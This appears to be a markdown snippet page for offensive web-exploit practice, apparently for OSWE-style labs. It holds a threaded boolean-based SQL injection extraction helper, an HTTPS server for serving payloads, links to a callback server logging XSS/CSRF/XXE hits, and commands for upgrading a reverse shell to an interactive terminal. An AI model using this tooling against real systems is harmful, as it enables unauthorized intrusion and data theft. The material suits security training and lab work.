# Code Snippets

Ready-to-run files are in [`scripts/`](scripts/):

| Script | Purpose |
|---|---|
| [exploit_template.py](scripts/exploit_template.py) | One-shot exploit skeleton: session, Burp proxy, a check after each step |
| [callback_server.py](scripts/callback_server.py) | Serves payloads and logs callbacks (XSS, CSRF, XXE) |

For more patterns (cookie stealing, multithreaded SQLi, `requests` reference) see
[rizemon/exploit-writing-for-oswe](https://github.com/rizemon/exploit-writing-for-oswe) and
[saunders-jake/oswe-resources](https://github.com/saunders-jake/oswe-resources).

## Threaded boolean-based extraction

```python
from concurrent.futures import ThreadPoolExecutor
import string

def extract(is_true, length, charset=string.printable.strip(), workers=10):
    """is_true(position, char) -> bool performs one injected request."""
    def at(pos):
        return next((c for c in charset if is_true(pos, c)), "?")

    with ThreadPoolExecutor(max_workers=workers) as pool:
        return "".join(pool.map(at, range(1, length + 1)))
```

## HTTPS server

`ssl.wrap_socket` was removed in Python 3.12, so use a context.

```python
from http.server import HTTPServer, SimpleHTTPRequestHandler
import ssl

ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
ctx.load_cert_chain("/tmp/server.pem")  # certificate and key in one file
httpd = HTTPServer(("0.0.0.0", 4443), SimpleHTTPRequestHandler)
httpd.socket = ctx.wrap_socket(httpd.socket, server_side=True)
httpd.serve_forever()
```

## Upgrade to an interactive shell (lab reverse shells)

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm        # enables clear and friends
# press Ctrl+Z to background the shell, then on your own machine:
stty raw -echo; fg
# press Enter twice
```
